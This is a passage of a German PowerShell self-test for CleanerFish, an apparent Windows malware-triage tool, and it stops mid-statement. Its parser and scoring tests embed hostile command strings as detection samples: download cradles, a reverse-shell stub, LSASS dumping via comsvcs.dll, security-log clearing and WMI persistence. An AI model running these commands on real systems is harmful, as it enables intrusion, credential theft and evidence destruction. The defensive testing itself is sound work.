<#
    Selftest.ps1 - Selbsttest von CleanerFish (ohne Administratorrechte lauffaehig).

    Prueft: Syntax/Kodierung aller Skripte, Vollstaendigkeit der Bewertungsregeln, Parser (Prefetch inkl. MAM-Kompression,
    Shimcache, UserAssist, ROT13), Befehlszeilen-/Pfadlogik, Scoring/Urteil, Berichtsexport (HTML-Encoding, CSP-Hash,
    JSON, CSV-Formelschutz), SQLite-Anbindung, Bereinigungsaktionen (nur im eigenen HKCU/TEMP) und optional
    einen Rauchtest aller Sammelfunktionen auf diesem Rechner (ohne Adminrechte teils eingeschraenkt).

    Start: powershell.exe -NoProfile -ExecutionPolicy Bypass -File .\tests\Selftest.ps1
#>

$RunCollectorSmoke = $true          # Sammelfunktionen auf diesem Rechner ausfuehren (nur lesend)
$SmokeSweepMaxEntries = 150000      # Obergrenze fuer den Dateisystem-Sweep im Rauchtest

$root = Split-Path -Parent $PSScriptRoot
$libDir = Join-Path $root 'lib'
foreach ($n in 'Native', 'Common', 'Collector', 'Collect-Execution', 'Collect-Persistence', 'Collect-System', 'Analyze', 'Report', 'Remediate') { . (Join-Path $libDir "$n.ps1") }

$results = New-Object System.Collections.Generic.List[object]
function Assert-B3n {
    param([string]$Name, [scriptblock]$Test)
    $ok = $false; $msg = ''
    try { $ok = [bool](& $Test | Select-Object -Last 1) } catch { $msg = "$($_.Exception.Message) [$(($_.ScriptStackTrace -split "`n")[0])]" }
    $results.Add([pscustomobject]@{ Test = $Name; Ok = $ok; Message = $msg })
    $color = if ($ok) { 'Green' } else { 'Red' }
    Write-Host ("[{0}] {1}{2}" -f $(if ($ok) { ' OK ' } else { 'FAIL' }), $Name, $(if ($msg) { " - $msg" })) -ForegroundColor $color
}

$tmp = Join-Path $env:TEMP ('B3nSelftest_' + [guid]::NewGuid().ToString('N').Substring(0, 8))
$null = New-Item -ItemType Directory -Path $tmp -Force
$now = [DateTime]::UtcNow
$script:B3nCfg = @{
    WindowStartUtc = $now.AddDays(-2); WindowEndUtc = $now.AddHours(1); AlertTimeUtc = $now.AddDays(-1)
    MaxHashBytes = 200MB; MaxEventsPerQuery = 500; AllowVssCopy = $false; FileSweepMaxFiles = 500; FileSweepMaxEntries = $SmokeSweepMaxEntries
    TargetPath = ''; TargetSha256 = ''; TargetFileName = 'b3n-selftest-dummy.exe'; TargetUser = ''; ToolRoot = $root
}
$script:B3nFileCache = @{}
$script:B3nLogLines = New-Object System.Collections.Generic.List[string]
$script:B3nArtifacts = New-Object System.Collections.Generic.List[object]
$script:B3nCoverage = New-Object System.Collections.Generic.List[object]
$script:B3nMounted = New-Object System.Collections.Generic.List[string]
$script:B3nCheckState = @{ Status = 'OK'; Notes = New-Object System.Collections.Generic.List[string] }
$script:B3nWorkDir = $tmp

try {
    # ===================================================================================== Statische Pruefungen
    $scripts = @(Get-ChildItem -LiteralPath $root -Recurse -Filter *.ps1 -File)
    foreach ($s in $scripts) {
        Assert-B3n "Syntax: $($s.Name)" {
            $errs = $null; $null = [System.Management.Automation.Language.Parser]::ParseFile($s.FullName, [ref]$null, [ref]$errs)
            if ($errs.Count) { throw ($errs | ForEach-Object { "Zeile $($_.Extent.StartLineNumber): $($_.Message)" }) -join '; ' }
            $true
        }
        Assert-B3n "UTF-8-BOM: $($s.Name)" {
            $b = [IO.File]::ReadAllBytes($s.FullName)
            $b.Length -ge 3 -and $b[0] -eq 0xEF -and $b[1] -eq 0xBB -and $b[2] -eq 0xBF
        }
    }

    Assert-B3n 'Jedes von den Sammlern gesetzte Flag hat eine Bewertungsregel' {
        $found = @{}
        foreach ($f in Get-ChildItem -LiteralPath $libDir -Filter 'Collect-*.ps1') {
            $t = Get-Content -Raw -LiteralPath $f.FullName
            $chunks = @()
            $chunks += [regex]::Matches($t, "-Flags\s+('[^']*'(?:\s*,\s*'[^']*')*)") | ForEach-Object { $_.Groups[1].Value }
            $chunks += [regex]::Matches($t, '-Flags\s+(\$\((?:[^()]|\((?:[^()]|\([^()]*\))*\))*\))') | ForEach-Object { ([regex]::Matches($_.Groups[1].Value, "\{\s*'([^']+)'\s*\}") | ForEach-Object { "'$($_.Groups[1].Value)'" }) -join ',' }
            $chunks += [regex]::Matches($t, "\`$flags\s*\+=\s*('[^']*')") | ForEach-Object { $_.Groups[1].Value }
            $chunks += [regex]::Matches($t, '\$flags\s*\+=\s*(\$\((?:[^()]|\([^()]*\))*\))') | ForEach-Object { ([regex]::Matches($_.Groups[1].Value, "\{\s*'([^']+)'\s*\}") | ForEach-Object { "'$($_.Groups[1].Value)'" }) -join ',' }
            $chunks += [regex]::Matches($t, "\`$flags\s*=\s*@\(([^)]*)\)") | ForEach-Object { $_.Groups[1].Value }
            $chunks += [regex]::Matches($t, "\`$flag\s*=\s*('[^']*'|@\{[^}]*\})") | ForEach-Object { $_.Groups[1].Value }
            $chunks += [regex]::Matches($t, "\bFlag\s*=\s*('[^']*')") | ForEach-Object { $_.Groups[1].Value }
            foreach ($c in $chunks) { foreach ($m in [regex]::Matches($c, "'([A-Z][A-Za-z0-9]+)'")) { $found[$m.Groups[1].Value] = $f.Name } }
        }
        $missing = @($found.Keys | Where-Object { -not $script:B3nFlagRules.ContainsKey($_) } | Sort-Object)
        if ($found.Count -lt 80) { throw "Nur $($found.Count) Flags erkannt - Pruefmuster veraltet?" }
        if ($missing.Count) { throw "Ohne Regel: $($missing -join ', ')" }
        $true
    }

    Assert-B3n 'Allowlist laedt und alle Regex sind gueltig' {
        $al = Import-B3nAllowlist -Path (Join-Path $root 'config\allowlist.json')
        $al.Entries.Count -ge 5 -and $al.TrustedPublishers -contains 'microsoft corporation'
    }

    # ===================================================================================== Parser
    Assert-B3n 'ROT13' { (ConvertFrom-B3nRot13 'Pbageby Cnary') -eq 'Control Panel' }

    Assert-B3n 'UserAssist-Daten (72 Byte)' {
        $d = New-Object byte[] 72
        [BitConverter]::GetBytes([int]7).CopyTo($d, 4)
        [BitConverter]::GetBytes([int]3).CopyTo($d, 8)
        [BitConverter]::GetBytes([int]65000).CopyTo($d, 12)
        $ft = [DateTime]::new(2026, 12, 1, 10, 0, 0, [DateTimeKind]::Utc)
        [BitConverter]::GetBytes($ft.ToFileTimeUtc()).CopyTo($d, 60)
        $r = ConvertFrom-B3nUserAssistData $d
        $r.RunCount -eq 7 -and $r.FocusCount -eq 3 -and $r.FocusTimeSec -eq 65 -and $r.LastRunUtc -eq $ft
    }

    Assert-B3n 'Shimcache Windows 10/11 ("10ts")' {
        $ms = New-Object IO.MemoryStream
        $bw = New-Object IO.BinaryWriter $ms
        $bw.Write([int]0x34); $bw.Write((New-Object byte[] (0x34 - 4)))
        $t1 = [DateTime]::new(2026, 11, 30, 8, 15, 0, [DateTimeKind]::Utc)
        foreach ($e in @(@{ P = '\??\C:\Users\bob\AppData\Local\Temp\evil.exe'; T = $t1 }, @{ P = 'C:\Windows\System32\cmd.exe'; T = $t1.AddDays(-3) })) {
            $pathBytes = [Text.Encoding]::Unicode.GetBytes($e.P)
            $data = [byte[]](1, 2, 3, 4)
            $entrySize = 2 + $pathBytes.Length + 8 + 4 + $data.Length
            $bw.Write([Text.Encoding]::ASCII.GetBytes('10ts')); $bw.Write([int]0); $bw.Write([int]$entrySize)
            $bw.Write([uint16]$pathBytes.Length); $bw.Write($pathBytes); $bw.Write([long]$e.T.ToFileTimeUtc()); $bw.Write([int]$data.Length); $bw.Write($data)
        }
        $bw.Flush()
        $r = @(ConvertFrom-B3nShimcacheBytes -Data $ms.ToArray())
        $r.Count -eq 2 -and $r[0].Path -eq 'C:\Users\bob\AppData\Local\Temp\evil.exe' -and $r[0].LastModifiedUtc -eq $t1 -and $r[1].Order -eq 2
    }

    # Prefetch v30 (Variante 2) als Rohdaten; zusaetzlich MAM-komprimiert mit RtlCompressBuffer (Xpress-Huffman).
    $pfBytes = New-Object byte[] 0x400
    [BitConverter]::GetBytes([int]30).CopyTo($pfBytes, 0)
    [Text.Encoding]::ASCII.GetBytes('SCCA').CopyTo($pfBytes, 4)
    [Text.Encoding]::Unicode.GetBytes('EVIL.EXE').CopyTo($pfBytes, 16)
    [BitConverter]::GetBytes([int]0x1EADBEEF).CopyTo($pfBytes, 76)
    [BitConverter]::GetBytes([int]0x128).CopyTo($pfBytes, 0x54)
    $run1 = [DateTime]::new(2026, 12, 7, 9, 30, 0, [DateTimeKind]::Utc)
    [BitConverter]::GetBytes($run1.ToFileTimeUtc()).CopyTo($pfBytes, 0x80)
    [BitConverter]::GetBytes($run1.AddHours(-5).ToFileTimeUtc()).CopyTo($pfBytes, 0x88)
    [BitConverter]::GetBytes([int]4).CopyTo($pfBytes, 0xC8)
    $strings = [Text.Encoding]::Unicode.GetBytes("\VOLUME{01d9aabbccddeeff-1a2b3c4d}\USERS\BOB\APPDATA\LOCAL\TEMP\EVIL.EXE`0\VOLUME{01d9aabbccddeeff-1a2b3c4d}\WINDOWS\SYSTEM32\NTDLL.DLL`0")
    $strings.CopyTo($pfBytes, 0x200)
    [BitConverter]::GetBytes([int]0x200).CopyTo($pfBytes, 0x64)
    [BitConverter]::GetBytes([int]$strings.Length).CopyTo($pfBytes, 0x68)

    Assert-B3n 'Prefetch v30 (Laufzaehler, Zeiten, Volume-Zuordnung)' {
        $r = ConvertFrom-B3nPrefetchBytes -Bytes $pfBytes -VolumeMap @{ '1a2b3c4d' = 'C:' }
        $r.ExeName -eq 'EVIL.EXE' -and $r.RunCount -eq 4 -and $r.RunCountReliable -and $r.RunTimes[0] -eq $run1 -and $r.RunTimes.Count -eq 2 -and
        $r.Files[0] -eq 'C:\USERS\BOB\APPDATA\LOCAL\TEMP\EVIL.EXE' -and $r.Hash -eq '1EADBEEF'
    }

    Assert-B3n 'Prefetch MAM-Dekompression (Xpress-Huffman, Roundtrip ueber ntdll)' {
        if (-not ('B3nSelftest.Compress' -as [type])) {
            Add-Type -Namespace B3nSelftest -Name Compress -MemberDefinition @'
[DllImport("ntdll.dll")] public static extern uint RtlGetCompressionWorkSpaceSize(ushort fmt, out uint ws, out uint fs);
[DllImport("ntdll.dll")] public static extern uint RtlCompressBuffer(ushort fmt, byte[] src, uint srcLen, byte[] dst, uint dstLen, uint chunk, out uint final, IntPtr ws);
'@
        }
        $ws = 0; $fs = 0
        if ([B3nSelftest.Compress]::RtlGetCompressionWorkSpaceSize(4, [ref]$ws, [ref]$fs) -ne 0) { throw 'WorkSpaceSize' }
        $work = [Runtime.InteropServices.Marshal]::AllocHGlobal([int]$ws)
        try {
            $dst = New-Object byte[] ($pfBytes.Length * 2 + 4096); $final = 0
            $st = [B3nSelftest.Compress]::RtlCompressBuffer(4, $pfBytes, $pfBytes.Length, $dst, $dst.Length, 4096, [ref]$final, $work)
            if ($st -ne 0) { throw ('RtlCompressBuffer 0x{0:X8}' -f $st) }
        }
        finally { [Runtime.InteropServices.Marshal]::FreeHGlobal($work) }
        $mam = New-Object byte[] (8 + $final)
        [byte[]](0x4D, 0x41, 0x4D, 0x04) | ForEach-Object -Begin { $i = 0 } -Process { $mam[$i++] = $_ }
        [BitConverter]::GetBytes([uint32]$pfBytes.Length).CopyTo($mam, 4)
        [Array]::Copy($dst, 0, $mam, 8, $final)
        $out = [CleanerFish.Native]::DecompressMam($mam)
        $out.Length -eq $pfBytes.Length -and [Convert]::ToBase64String($out) -eq [Convert]::ToBase64String($pfBytes) -and
        ([CleanerFish.Native]::DecompressMam($pfBytes)).Length -eq $pfBytes.Length
    }

    # ===================================================================================== Befehlszeilen, Pfade, Muster
    Assert-B3n 'Befehlszeile mit Anfuehrungszeichen' { (Resolve-B3nCommand '"C:\Program Files\Vendor\app.exe" -silent').Exe -eq 'C:\Program Files\Vendor\app.exe' }
    Assert-B3n 'rundll32: Systempfad und DLL-Argument' {
        $r = Resolve-B3nCommand 'rundll32.exe C:\Users\bob\AppData\Roaming\x\evil.dll,Start'
        $r.Exe -like '*\System32\rundll32.exe' -and @($r.ArgPaths) -contains 'C:\Users\bob\AppData\Roaming\x\evil.dll'
    }
    Assert-B3n 'URL-Erkennung' { @((Resolve-B3nCommand 'mshta.exe http://10.1.2.3/a.hta').Urls) -contains 'http://10.1.2.3/a.hta' }
    Assert-B3n 'Pfadklassen' {
        (Get-B3nPathClass "$env:SystemRoot\System32\cmd.exe") -eq 'System' -and (Get-B3nPathClass "$env:SystemRoot\Temp\a.exe") -eq 'UserWritable' -and
        (Get-B3nPathClass "$env:ProgramFiles\x\a.exe") -eq 'ProgramFiles' -and (Get-B3nPathClass "$env:USERPROFILE\AppData\Roaming\a.exe") -eq 'UserWritable' -and
        (Get-B3nPathClass '\\srv\share\a.exe') -eq 'Network' -and (Get-B3nPathClass '\\corp.local\SYSVOL\corp.local\scripts\a.bat') -eq 'DomainShare' -and
        (Get-B3nPathClass 'Q:\tools\a.exe') -eq 'Other' -and (Get-B3nPathClass 'a.exe') -eq 'Unknown'
    }
    Assert-B3n 'Verdaechtige Muster' {
        $ids = @(Get-B3nPatternHits 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA' | ForEach-Object { $_.Id })
        $ids -contains 'EncodedCommand' -and $ids -contains 'HiddenWindow'
    }
    Assert-B3n '-EncodedCommand wird dekodiert (auch gekuerzt), -ExecutionPolicy nicht' {
        $b = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('IEX (New-Object Net.WebClient).DownloadString("http://203.0.113.9/a")'))
        (ConvertFrom-B3nEncodedCommand "powershell.exe -nop -enc $b") -like 'IEX (New-Object*203.0.113.9/a")' -and
        (ConvertFrom-B3nEncodedCommand "powershell -ec $($b.Substring(0, 41)) [gekuerzt]") -like 'IEX (New-Object*' -and
        $null -eq (ConvertFrom-B3nEncodedCommand 'powershell.exe -ExecutionPolicy Bypass -File C:\x\aaaaaaaaaaaaaaaaaaaa.ps1')
    }
    Assert-B3n 'Keine Muster bei harmloser Befehlszeile' { @(Get-B3nPatternHits '"C:\Program Files\Vendor\app.exe" /background').Count -eq 0 }
    Assert-B3n 'Relativer Pfad wird nicht als Datei ausgewertet' { $null -eq (Get-B3nFileInfo 'notepad.exe') }
    Assert-B3n 'Pfade mit ungueltigen Zeichen werfen nicht' {
        (Test-B3nLolbin '"C:\Windows\System32\cmd.exe" /c echo <x>|y') -eq $false -and (Test-B3nLolbin 'C:\Windows\System32\CMD.EXE') -and
        (Test-B3nInterestingExtension 'C:\a<b>\evil.ps1') -and -not (Test-B3nInterestingExtension 'C:\x.y\noext')
    }
    Assert-B3n 'Registry-Werte: REG_BINARY/REG_MULTI_SZ werden nicht entrollt' {
        $k = [pscustomobject]@{ Values = @{ B = [byte[]](1, 2, 3); M = [string[]]@('nur-einer'); S = 'x'; D = 1 } }
        (Get-B3nRegValue $k 'B') -is [byte[]] -and (Get-B3nRegValue $k 'M') -is [string[]] -and (Get-B3nRegValue $k 'S') -eq 'x' -and
        (Get-B3nRegValue $k 'D') -eq 1 -and $null -eq (Get-B3nRegValue $k 'fehlt')
    }
    Assert-B3n 'JSON-Zugriff auf Dictionary<string,object> (JavaScriptSerializer)' {
        Add-Type -AssemblyName System.Web.Extensions
        $o = (New-Object System.Web.Script.Serialization.JavaScriptSerializer).DeserializeObject('{"extensions":{"settings":{"abc":{"location":4}}}}')
        (Get-B3nJsonValue $o 'extensions', 'settings', 'abc', 'location') -eq 4 -and $null -eq (Get-B3nJsonValue $o 'extensions', 'missing')
    }

    $tgt = [pscustomobject]@{
        InputPath = 'C:\Users\bob\AppData\Roaming\upd\evil.exe'; InputSha256 = ('A' * 64); InputName = $null
        Paths = @('c:\users\bob\appdata\roaming\upd\evil.exe'); Names = @('evil.exe', 'averyveryverylongmalwarename123.exe'); Sha256 = @('A' * 64); Sha1 = @()
        Info = $null; Copies = @(); Defined = $true
    }
    Assert-B3n 'Zielabgleich Name mit Wortgrenzen' {
        (Test-B3nTargetText 'cmd /c C:\x\evil.exe /s' -Target $tgt) -eq 'Name' -and $null -eq (Test-B3nTargetText 'C:\x\notevil.exe' -Target $tgt) -and
        (Test-B3nTargetText 'C:\Users\bob\AppData\Roaming\upd\evil.exe' -Target $tgt) -eq 'Path'
    }
    Assert-B3n 'Prefetch-Kuerzung auf 29 Zeichen' { Test-B3nTargetName 'AVERYVERYVERYLONGMALWARENAME1' -Target $tgt }

    # ===================================================================================== Bewertung und Urteil
    $win = $now.AddDays(-1)
    $fiEvil = [pscustomobject]@{ Path = 'C:\Users\bob\AppData\Roaming\upd\evil.exe'; Exists = $true; Size = 4096; CreatedUtc = $win; ModifiedUtc = $win; Sha256 = ('A' * 64); Sha1 = $null
        IsPE = $true; SigStatus = 'NotSigned'; Signer = $null; SignerOrg = $null; Company = $null; OriginalName = $null; Owner = 'PC\bob'; ZoneId = 3; HostUrl = 'http://198.51.100.7/evil.exe'; ReferrerUrl = $null; Streams = @(); Hidden = $false; Error = $null }
    $fiMs = [pscustomobject]@{ Path = "$env:SystemRoot\System32\SecurityHealthSystray.exe"; Exists = $true; Size = 1; Sha256 = ('B' * 64); Sha1 = $null; IsPE = $true; SigStatus = 'Valid'
        Signer = 'CN=Microsoft Windows, O=Microsoft Corporation'; SignerOrg = 'Microsoft Corporation'; ZoneId = $null; HostUrl = $null; Streams = @(); Hidden = $false; Error = $null }
    $me = [pscustomobject]@{ Sid = 'S-1-5-21-1-2-3-1001'; User = 'PC\bob'; ProfilePath = 'C:\Users\bob'; Root = 'S-1-5-21-1-2-3-1001'; ClassesRoot = $null; HiveFile = $null; ClassesFile = $null; Mode = 'Live'; Note = ''; IsSystem = $false }
    $arts = @(
        (New-B3nArtifact -Check 'RunKey' -Category Persistence -Title 'Run-Eintrag: Updater' -Name 'Updater' -Time $win -User 'PC\bob' -Path $fiEvil.Path -CommandLine "`"$($fiEvil.Path)`" -silent" `
                -Location 'HKU\S-1-5-21-1-2-3-1001\Software\Microsoft\Windows\CurrentVersion\Run' -FileInfo $fiEvil `
                -Remediation (New-B3nRegHint -Type RegistryValueDelete -Hive HKU -UserEntry $me -SubPath 'Software\Microsoft\Windows\CurrentVersion\Run' -ValueName 'Updater'))
        (New-B3nArtifact -Check 'Prefetch' -Category Execution -ExecEvidence Strong -Title 'Prefetch: EVIL.EXE (1x ausgefuehrt)' -Name 'EVIL.EXE' -Time $win.AddMinutes(5) -TimeKind 'Letzte Ausfuehrung' -Path $fiEvil.Path -User 'PC\bob')
        (New-B3nArtifact -Check 'Sysmon1' -Category Execution -ExecEvidence Strong -Title 'Prozessstart (Sysmon): evil.exe' -Name 'evil.exe' -Time $win.AddMinutes(4) -TimeKind 'Prozessstart' -Path $fiEvil.Path -User 'PC\bob' `
                -Details @{ Parent = 'C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE' })
        (New-B3nArtifact -Check 'RunKey' -Category Persistence -Title 'Run-Eintrag: SecurityHealth' -Name 'SecurityHealth' -Path $fiMs.Path -CommandLine '%windir%\system32\SecurityHealthSystray.exe' -FileInfo $fiMs)
        (New-B3nArtifact -Check 'IFEO' -Category Persistence -Title 'IFEO-Debugger fuer sethc.exe' -Name 'sethc.exe' -Path "$env:SystemRoot\System32\cmd.exe" -CommandLine 'cmd.exe' -Flags 'IFEODebugger', 'IFEOAccessibility')
        (New-B3nArtifact -Check 'Service' -Category Persistence -Title 'Dienst: Dummy' -Name 'Dummy' -Path "$env:SystemRoot\System32\svchost.exe" -FileInfo ([pscustomobject]@{ Path = "$env:SystemRoot\System32\svchost.exe"; Exists = $true; IsPE = $true; SigStatus = 'Valid'; SignerOrg = 'Microsoft Corporation'; Error = $null }))
        (New-B3nArtifact -Check 'Prefetch' -Category Execution -ExecEvidence Strong -Title 'Prefetch: POWERSHELL.EXE (erwaehnt Datei)' -Name 'POWERSHELL.EXE' -Time $win.AddDays(-20) `
                -TimeKind 'Letzte Ausfuehrung' -Path "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" -Text 'Geladene Dateien: C:\Users\bob\AppData\Roaming\upd\evil.exe')
        (New-B3nArtifact -Check 'FileSweep' -Category FileSystem -Title '<script>alert(1)</script>' -Name 'x' -Time $win -Path 'C:\Users\bob\Downloads\x.txt' -CommandLine '=HYPERLINK("http://x")')
    )
    $coll = [pscustomobject]@{
        Meta        = [pscustomobject]@{ ComputerName = 'TEST<PC>'; CollectedBy = 'selftest'; StartedUtc = $now; FinishedUtc = $now; ToolVersion = $script:B3nVersion; PSVersion = '5.1'
            WindowStart = $script:B3nCfg.WindowStartUtc; WindowEnd = $script:B3nCfg.WindowEndUtc; AlertTimeUtc = $script:B3nCfg.AlertTimeUtc; TargetUser = 'bob' }
        Target      = $tgt; Environment = $null; Users = @($me)
        Artifacts   = $arts
        Coverage    = @([pscustomobject]@{ Area = 'A'; Check = 'Test'; Status = 'OK'; Count = 1; Message = ''; Seconds = 0 })
        Log         = @('Testzeile <b>')
    }
    $allow = Import-B3nAllowlist -Path (Join-Path $root 'config\allowlist.json')
    $an = Invoke-B3nAnalysis -Collection $coll -Allowlist $allow
    $byTitle = @{}; foreach ($f in $an.Findings) { $byTitle[$f.Title] = $f }

    Assert-B3n 'Run-Key auf gemeldete Datei => Kritisch mit Hash-Bezug' { $f = $byTitle['Run-Eintrag: Updater']; $f.Severity -eq 'Kritisch' -and $f.TargetMatch -eq 'Hash' }
    Assert-B3n 'Prefetch der Datei => Pfad-Bezug, Kritisch' { $f = $byTitle['Prefetch: EVIL.EXE (1x ausgefuehrt)']; $f.TargetMatch -eq 'Path' -and $f.Severity -eq 'Kritisch' }
    Assert-B3n 'Allowlist: SecurityHealth => Info, als allowlisted markiert' { $f = $byTitle['Run-Eintrag: SecurityHealth']; $f.Allowlisted -and $f.Severity -eq 'Info' }
    Assert-B3n 'IFEO-Bedienungshilfe => Kritisch' { $byTitle['IFEO-Debugger fuer sethc.exe'].Severity -eq 'Kritisch' }
    Assert-B3n 'Microsoft-signierter Systemdienst => Info, Score 0' { $f = $byTitle['Dienst: Dummy']; $f.Severity -eq 'Info' -and $f.Score -eq 0 }
    Assert-B3n 'Jeder Fund hat Begruendungen und eine Id' { @($an.Findings | Where-Object { -not $_.Id -or ($_.Score -gt 0 -and -not @($_.Reasons).Count) }).Count -eq 0 }
    Assert-B3n 'Urteil: Ausfuehrung nachgewiesen, Zeitraum, Ausloeser' {
        $v = $an.Verdict
        $v.ExecutedLevel -eq 'Strong' -and $v.FirstExecutionUtc -eq $win.AddMinutes(4) -and $v.LastExecutionUtc -eq $win.AddMinutes(5) -and
        @($v.Triggers | Where-Object { $_ -like '*OUTLOOK.EXE*' }).Count -eq 1 -and $v.TargetUserNote -like '*ist unter den Benutzern*'
    }
    Assert-B3n 'Blosse Erwaehnung (Prefetch-Dateiliste) ist Kontext, kein Ausfuehrungsbeleg' {
        $f = $byTitle['Prefetch: POWERSHELL.EXE (erwaehnt Datei)']
        $f.TargetMatch -eq 'Path' -and $f.TargetDirect -eq $false -and $byTitle['Prefetch: EVIL.EXE (1x ausgefuehrt)'].TargetDirect -and
        @($f.Reasons | Where-Object { $_.Text -like '*im Inhalt erwaehnt*' -and $_.Points -eq 40 }).Count -eq 1
    }
    Assert-B3n 'Empfehlung: Neuaufsetzen (Ausfuehrung + Persistenz + IFEO)' { $an.Verdict.Recommendation.Level -eq 'Neuaufsetzen' }
    Assert-B3n 'Timeline enthaelt AV-Alarm und ist sortiert' {
        $tl = @($an.Timeline)
        $sorted = @($tl | Sort-Object TimeUtc)
        @($tl | Where-Object { $_.Kind -eq 'AV-Alarm' }).Count -eq 1 -and (($tl | ForEach-Object { $_.TimeUtc }) -join '|') -eq (($sorted | ForEach-Object { $_.TimeUtc }) -join '|')
    }
    Assert-B3n 'Bereinigungskandidaten: Run-Key ja, allowlisted/Info nein' {
        $c = @(Get-B3nRemediationCandidates -Analysis $an -MinSeverity 'Kritisch' | ForEach-Object { $_.Title })
        $c -contains 'Run-Eintrag: Updater' -and $c -notcontains 'Run-Eintrag: SecurityHealth' -and $c -notcontains 'Dienst: Dummy'
    }
    Assert-B3n 'Remote-Pfad: CLIXML-Roundtrip liefert identische Bewertung' {
        $c2 = [System.Management.Automation.PSSerializer]::Deserialize([System.Management.Automation.PSSerializer]::Serialize($coll, 20))
        $a2 = Invoke-B3nAnalysis -Collection $c2 -Allowlist $allow
        (($a2.Findings | ForEach-Object { "$($_.Title)=$($_.Score)" }) -join ';') -eq (($an.Findings | ForEach-Object { "$($_.Title)=$($_.Score)" }) -join ';')
    }

    # ===================================================================================== Praezision (weniger Rauschen)
    Assert-B3n 'Unquotierter Pfad ohne existierende Datei: nicht bei "C:\Program" abschneiden' {
        (Resolve-B3nCommand 'C:\Program Files\Gone Vendor\bin\drv64.sys -x').Exe -eq 'C:\Program Files\Gone Vendor\bin\drv64.sys'
    }
    Assert-B3n 'Muster: Download-Cradle/Reverse Shell stark, Download oder IEX allein schwach' {
        $ids = { param($t) @(Get-B3nPatternHits $t | ForEach-Object { $_.Id }) }
        (& $ids "iwr('http://10.2.0.5/p.ps1')|iex") -contains 'DownloadCradle' -and (& $ids 'IEX (New-Object Net.WebClient).DownloadString("http://x/a")') -contains 'DownloadCradle' -and
        (& $ids '$c = New-Object System.Net.Sockets.TCPClient("1.2.3.4",87);$s = $c.GetStream()') -contains 'ReverseShell' -and
        (& $ids 'Invoke-ConPtyShell -RemoteIp 203.0.113.5 -RemotePort 87') -contains 'OffensiveTool' -and
        @(Get-B3nPatternHits 'Invoke-WebRequest https://example.org/a.zip -OutFile a.zip' | Where-Object { $_.Points -ge 25 }).Count -eq 0
    }
    Assert-B3n 'Muster: Credential-Dumping, Log-Loeschung, WMI-Persistenz, Tunnel; harmlos ohne Treffer' {
        $ids = { param($t) @(Get-B3nPatternHits $t | ForEach-Object { $_.Id }) }
        (& $ids 'rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\t\l.dmp full') -contains 'CredDump' -and
        (& $ids 'wevtutil cl Security') -contains 'LogClear' -and
        (& $ids 'Set-WmiInstance -Class CommandLineEventConsumer') -contains 'WmiSubscription' -and
        (& $ids 'cloudflared.exe tunnel --url http://localhost:3389') -contains 'Tunnel' -and
        (& $ids 'sc.exe config Spooler binPath= "C:\Users\Public\x.exe"') -contains 'ServiceCreate' -and
        @(Get-B3nPatternHits 'sc.exe query Spooler').Count -eq 0
    }
    Assert-B3n 'IOC-Liste: Hash mit/ohne Bezeichnung, Kommentare, Kleinschreibung' {
        $iocFile = Join-Path $env:TEMP "b3n_ioc_$PID.txt"
        "# Kommentar`n$('a' * 64);Testfamilie`n$('B' * 64)`nkein-hash" | Set-Content -LiteralPath $iocFile -Encoding UTF8
        try { $m = Import-B3nIocHashes $iocFile } finally { Remove-Item -LiteralPath $iocFile -Force }
        $m.Count -eq 2 -and $m[('A' * 64)] -eq 'Testfamilie' -and $m.ContainsKey(('B' * 64)) -and
        (Import-B3nIocHashes 'C:\gibt\es\nicht.txt').Count -eq 0
    }
    Assert-B3n 'PCA-Zeilen: LaunchDic und GeneralDb, Muell wird ignoriert' {
        $a = ConvertFrom-B3nPcaLine 'C:\Users\bob\AppData\Local\Temp\evil.exe|2026-12-01 10:23:45.123'
        $b = ConvertFrom-B3nPcaLine '2026-12-01 10:24:00.000|2|%localappdata%\x\tool.exe|desc|vendor|1.0|id|msg'
        $a.Launch -and $a.TimeUtc.Hour -eq 10 -and $a.TimeUtc.Kind -eq 'Utc' -and -not $b.Launch -and $b.Path -eq '%localappdata%\x\tool.exe' -and
        $null -eq (ConvertFrom-B3nPcaLine 'kein Eintrag') -and $null -eq (ConvertFrom-B3nPcaLine 'a|keine Zeit')
    }
    Assert-B3n 'Fernwartungslogs: AnyDesk und TeamViewer' {
        $a = ConvertFrom-B3nRemoteLogLine -Tool AnyDesk -Line 'Incoming    2026-12-01, 10:23    Passwd    123456789    123456789'
        $r = ConvertFrom-B3nRemoteLogLine -Tool AnyDesk -Line 'Incoming    2026-12-01, 10:24    REJECTED    987654321    987654321'
        $t = ConvertFrom-B3nRemoteLogLine -Tool TeamViewer -Line "555666777`tSupport-PC`t01-12-2026 10:25:00`t01-12-2026 10:40:00`tbob`tRemoteControl`t{guid}"
        $o = ConvertFrom-B3nRemoteLogLine -Tool AnyDesk -Line 'Outgoing    2026-09-27, 13:05    User    123456789    123456789'
        $o.Outgoing -and $o.TimeUtc.Hour -eq 13 -and -not $a.Outgoing -and $a.RemoteId -eq '123456789' -and -not $a.Rejected -and $r.Rejected -and $t.RemoteName -eq 'Support-PC' -and $t.TimeUtc.Day -eq 1 -and $t.TimeUtc.Month -eq 12 -and
        $null -eq (ConvertFrom-B3nRemoteLogLine -Tool AnyDesk -Line 'Unsinn') -and $null -eq (ConvertFrom-B3nRemoteLogLine -Tool TeamViewer -Line 'Unsinn')
    }
    Assert-B3n 'Fernwartungstools: Liste trifft Pfade, keine Alltagsprogramme' {
        $tool = { param($p) Get-B3nRemoteTool ([pscustomobject]@{ Path = $p; Name = $null; FileInfo = $null }) }
        (& $tool 'C:\Users\bob\Downloads\AnyDesk.exe') -eq 'AnyDesk' -and (& $tool 'C:\Program Files (x86)\ScreenConnect Client (abc)\ScreenConnect.ClientService.exe') -eq 'ScreenConnect' -and
        -not (& $tool 'C:\Windows\System32\svchost.exe') -and -not (& $tool 'C:\Program Files\Vendor\app.exe')
    }
    Assert-B3n 'Fernwartung: installiert => Info, portabel oder Verbindung im Zeitraum => Verdaechtig' {
        $rc = [pscustomobject]@{ Meta = $coll.Meta; Target = [pscustomobject]@{ Defined = $false; Paths = @(); Names = @(); Sha256 = @(); Sha1 = @() }; Environment = $null; Users = @($me); Coverage = @(); Log = @(); Artifacts = @(
